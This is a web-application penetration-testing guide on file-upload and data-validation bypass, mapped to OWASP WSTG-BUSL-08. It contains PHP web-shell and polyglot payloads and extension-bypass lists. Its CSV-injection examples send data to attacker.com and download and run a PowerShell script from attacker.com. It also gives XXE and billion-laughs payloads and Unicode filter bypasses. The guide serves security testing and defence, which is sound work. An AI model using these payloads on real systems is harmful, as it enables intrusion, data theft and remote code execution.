# File and Data Validation Bypass

> **OWASP Mapping:** WSTG-BUSL-08 — Test Upload of Unexpected File Types
> **OWASP Top 10:** A04:2021 — Insecure Design
> **CWE:** CWE-20 — Improper Input Validation
> **Detection Risk:** Low
> **Impact Risk:** Medium

---

## Strategic Overview

File and data validation represents the application's attempt to enforce constraints on what users can upload, import, and submit. When these validations are implemented only on the client side, rely on a single verification method, or fail to account for edge cases in character encoding and format interpretation, attackers can bypass them to upload malicious files, inject payloads through data imports, or manipulate application behavior through crafted input.

This category spans a wide range of attacks: uploading a web shell disguised as an image, injecting formulas through CSV import, bypassing filename restrictions through Unicode normalization, and exploiting differences in how systems interpret the same data. The common thread is that the application makes assumptions about the format, type, or content of user-supplied data, and those assumptions can be violated.

The detection risk is low because validation bypass typically produces requests that appear normal to network-level monitoring. A file upload with a valid Content-Type header and a `.jpg` extension looks legitimate, even if the file contains PHP code.

---

## Technical Deep-Dive

### File Type Validation Bypass

Applications typically validate file types through three mechanisms: file extension, MIME type (Content-Type header), and magic bytes (file signature). Each can be bypassed independently.

#### Extension-Based Bypass

**Double extensions:**
```
shell.php.jpg       # Server may process as PHP if configured to handle .php anywhere
shell.jpg.php       # Reverse order
shell.php.         # Trailing dot (Windows strips it)
shell.php%00.jpg   # Null byte truncation (legacy systems)
shell.php;.jpg     # Semicolon separator (Apache misconfiguration)
```

**Case variation:**
```
shell.pHp
shell.PHP
shell.Php
```

**Alternative extensions for PHP:**
```
shell.php3, shell.php4, shell.php5, shell.php7
shell.phtml, shell.pht, shell.phps
shell.pgif (PHP-GIF polyglot)
.inc, .module, .profile (Drupal-specific)
```

**Alternative extensions for ASP.NET:**
```
shell.aspx, shell.ashx, shell.asmx
shell.ascx, shell.soap, shell.config
shell.cshtml, shell.vbhtml
```

**Alternative extensions for Java:**
```
shell.jsp, shell.jspx, shell.jsw
shell.jsv, shell.jspf, shell.wss
shell.do, shell.action
```

#### MIME Type Bypass

The Content-Type header is client-controlled and trivially modified:

```http
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
------Boundary--
```

The server sees `Content-Type: image/jpeg` but the file content is PHP. If validation relies solely on the header, the bypass succeeds.

**Testing methodology:**
1. Upload a legitimate file and capture the request
2. Replace the file content with a malicious payload
3. Keep the original Content-Type header
4. If rejected, try every combination: correct extension + wrong MIME, wrong extension + correct MIME, etc.

#### Magic Bytes Bypass

File signatures (magic bytes) identify file types by their first few bytes:

| Format | Magic Bytes (hex) | ASCII |
|---|---|---|
| JPEG | FF D8 FF E0 | .... |
| PNG | 89 50 4E 47 | .PNG |
| GIF | 47 49 46 38 | GIF8 |
| PDF | 25 50 44 46 | %PDF |
| ZIP | 50 4B 03 04 | PK.. |
| BMP | 42 4D | BM |

**Polyglot file creation (GIF + PHP):**
```
GIF89a<?php system($_GET['cmd']); ?>
```

The file starts with valid GIF magic bytes but contains PHP code. Upload as `shell.gif.php` or `shell.php` with magic byte validation satisfied.

**JPEG polyglot:**
```python
# Create a valid JPEG that contains PHP in EXIF comment
from PIL import Image
img = Image.new('RGB', (1, 1))
img.save('polyglot.php.jpg')

# Then inject PHP into EXIF data
# exiftool -Comment='<?php system($_GET["cmd"]); ?>' polyglot.php.jpg
```

**PNG with embedded payload:**
Insert code into the IDAT chunk of a valid PNG. Some image processing libraries preserve these chunks when resizing.

### File Size Limit Bypass

**Chunked transfer encoding:**
```http
POST /upload HTTP/1.1
Transfer-Encoding: chunked

5
Hello
6
 World
0

```

The server may not calculate total size correctly when receiving chunked data.

**Content-Length manipulation:**
```http
POST /upload HTTP/1.1
Content-Length: 100

[actual payload of 100000 bytes]
```

If the server validates Content-Length against the limit but reads beyond it, the full payload is processed.

**Multiple small uploads + concatenation:**
If the application supports resumable uploads, upload in chunks that are each under the size limit.

### Data Format Validation Bypass

#### Regex Bypass

Common regex mistakes that enable bypass:

```
# Intended to match emails
Pattern: .*@.*\..*
Bypass: anything@anything.anything (too permissive)

# Missing anchors
Pattern: [a-zA-Z0-9]+
Bypass: payload<script>alert(1)</script>valid

# Dot matches everything in single-line mode
Pattern: ^[a-z]+$
Bypass: valid\npayload (if multiline mode is enabled, ^ matches start of each line)

# Case sensitivity
Pattern: ^(APPROVED|DENIED)$
Bypass: approved (lowercase not matched, but application accepts it)
```

#### Unicode Normalization Bypass

Applications that normalize Unicode after validation are vulnerable:

```
Input validation allows: A-Z, a-z, 0-9
Unicode input: admin\u{00AD}istrator  (soft hyphen between 'n' and 'i')
After NFC normalization: administrator

Input: \u{FF41}\u{FF44}\u{FF4D}\u{FF49}\u{FF4E}  (fullwidth "admin")
After NFKC normalization: admin
```

**Practical example -- WAF bypass:**
```
Blocked: <script>alert(1)</script>
Bypass: <\u{FF53}cript>alert(1)</\u{FF53}cript>
After normalization: <script>alert(1)</script>
```

### Import/Export Functionality Abuse

#### CSV Injection (Formula Injection)

When user-supplied data is exported to CSV and opened in Excel, formula characters trigger execution:

```
Malicious input in a form field:
=cmd|'/C calc'!A0
=HYPERLINK("https://attacker.com/steal?data="&A1, "Click here")
+cmd|'/C powershell -ep bypass -nop -w hidden IEX(New-Object Net.WebClient).DownloadString("https://attacker.com/shell.ps1")'!A0
@SUM(1+1)*cmd|'/C calc'!A0
-cmd|'/C calc'!A0
```

**DDE (Dynamic Data Exchange):**
```
=DDE("cmd";"/C calc";"_")
```

**Testing approach:**
1. Find any field where user input appears in an exported CSV/Excel file
2. Enter formula payloads in that field
3. Export the data as CSV
4. Open in Excel -- does the formula execute?

#### XML Injection in Import

When importing XML data, test for XXE (XML External Entity):

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE data [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<import>
  <record>
    <name>&xxe;</name>
    <value>test</value>
  </record>
</import>
```

Also test for XML bomb (billion laughs):
```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<data>&lol4;</data>
```

### Batch Processing Manipulation

When applications process data in batches (bulk import, batch operations):

**Record injection:**
```json
{
  "records": [
    {"name": "Legitimate User", "role": "user"},
    {"name": "Attacker", "role": "admin"}
  ]
}
```

If the batch processor applies less strict validation than individual record creation, the attacker can inject records with elevated privileges.

**Batch size manipulation:**
```
Normal batch: 100 records
Test: 1,000,000 records (DoS through resource exhaustion)
Test: 0 records (empty batch -- error handling)
Test: -1 records (negative count parameter)
```

**Inter-record dependencies:**
```json
{
  "records": [
    {"id": 1, "action": "create", "role": "admin"},
    {"id": 1, "action": "update", "role": "user"}
  ]
}
```

Which operation wins? The first or last? Can you create an admin then "update" to user (audit shows user creation) while the admin persists?

### Data Integrity Testing

**Modifying data in transit:**

For multi-step workflows where data is submitted across multiple requests:
```
Step 1: Select product (product_id=123, price=99.99)
Step 2: Enter shipping (address, method)
Step 3: Confirm order

Between steps 2 and 3, modify the product_id or price in the confirmation request.
Does the server validate consistency between steps?
```

**Hash/checksum bypass:**
If the application includes a data integrity hash:
```http
POST /api/submit HTTP/1.1
{"data": "modified_value", "checksum": "original_checksum"}
```

Test whether the checksum is validated. If the hash algorithm is known (MD5, SHA1), recalculate the checksum for the modified data.

**Signed data manipulation:**
If data is signed with a JWT or HMAC:
- Try the `none` algorithm for JWT
- Try removing the signature entirely
- Try using a known/default signing key

### Character Set Manipulation

#### Homoglyph Attacks

Replace characters with visually identical characters from different Unicode blocks:

```
Legitimate: admin@company.com
Homoglyph: admin@compаny.com  (Cyrillic 'а' U+0430 instead of Latin 'a' U+0061)

Legitimate: paypal.com
Homoglyph: pаypal.com  (Cyrillic 'а')
Homoglyph: paypaI.com  (uppercase 'I' instead of lowercase 'l')
```

**Application to usernames:**
```
Register as: аdmin  (Cyrillic 'а')
If the application does not normalize Unicode, this is a different username than "admin"
But visually indistinguishable, enabling social engineering
```

#### Unicode Bypass of Filters

**Case mapping exploits:**
```
Input filter blocks: ADMIN, admin
Bypass: admın (Turkish dotless i, U+0131)
After uppercase: ADMIN (in Turkish locale, ı -> I, but i -> I is different)
```

**Width variants:**
```
Blocked: <script>
Bypass: \uFF1Cscript\uFF1E  (fullwidth < and >)
After NFKC: <script>
```

**Overlong UTF-8 encoding:**
```
/ = 2F (standard)
/ = C0 AF (overlong 2-byte)
/ = E0 80 AF (overlong 3-byte)
```

Legacy parsers may accept overlong encodings, bypassing path traversal filters while the filesystem resolves to the same path.

### Burp Suite Techniques

**Repeater for Data Manipulation:**
1. Capture a file upload or data submission request
2. In Repeater, modify one validation target at a time:
   - Change only the extension (keep content and MIME)
   - Change only the MIME type (keep extension and content)
   - Change only the magic bytes (keep extension and MIME)
3. Document which combination of validations the server enforces
4. Build a polyglot that passes all enforced validations while containing a payload

**Intruder for Format Fuzzing:**
1. Create a payload list of file extensions, MIME types, or Unicode characters
2. Use Intruder to iterate through each variation
3. Filter responses: 200 OK indicates accepted, 400/415 indicates blocked
4. Identify which variations bypass validation

**Content-Type scanning:**
Configure Intruder with a list of MIME types as the payload, setting the Content-Type header as the injection point. This reveals which types the server accepts.

**Hex editing in Repeater:**
Switch to the hex view in Repeater to modify magic bytes directly. Add `47 49 46 38 39 61` at the start of a PHP file to create a GIF header polyglot.

---

## Detection & Mitigation Awareness

**Detection indicators:**
- Files uploaded with mismatched extension and content type
- Uploaded files containing executable code patterns
- CSV exports being accessed immediately after injection-pattern data was entered
- Import operations with unusually large record counts
- Requests containing Unicode characters uncommon for the application's locale

**Common defenses:**
- Content-type validation using magic bytes (not just extension or MIME header)
- Image re-encoding: convert uploaded images through an image library, stripping any embedded code
- Filename sanitization: generate random filenames server-side, ignoring the uploaded name
- CSV export escaping: prefix formula characters with a single quote
- XML parser hardening: disable DTD processing, disable external entities
- Unicode normalization before validation, not after
- Upload directory configured to prevent script execution

---

## Cross-References

- [File Upload Attacks](../08-server-side-attacks/file-upload.md) -- detailed file upload exploitation techniques
- [Header Injection](../06-injection-attacks/header-injection.md) -- injection via HTTP headers in data processing
- [XXE](../06-injection-attacks/xxe.md) -- XML external entity injection in import functionality
- [Logic Flaw Methodology](logic-flaw-methodology.md) -- systematic approach to finding validation gaps

---

## References

- OWASP WSTG: WSTG-BUSL-08 Test Upload of Unexpected File Types
- CWE-20: Improper Input Validation
- CWE-434: Unrestricted Upload of File with Dangerous Type
- OWASP CSV Injection Prevention Cheat Sheet
- PortSwigger Web Security Academy: File Upload Vulnerabilities
- Unicode Security Guide (unicode.org/reports/tr36/)
- "The Web Application Hacker's Handbook" -- Chapter 12: Attacking Users
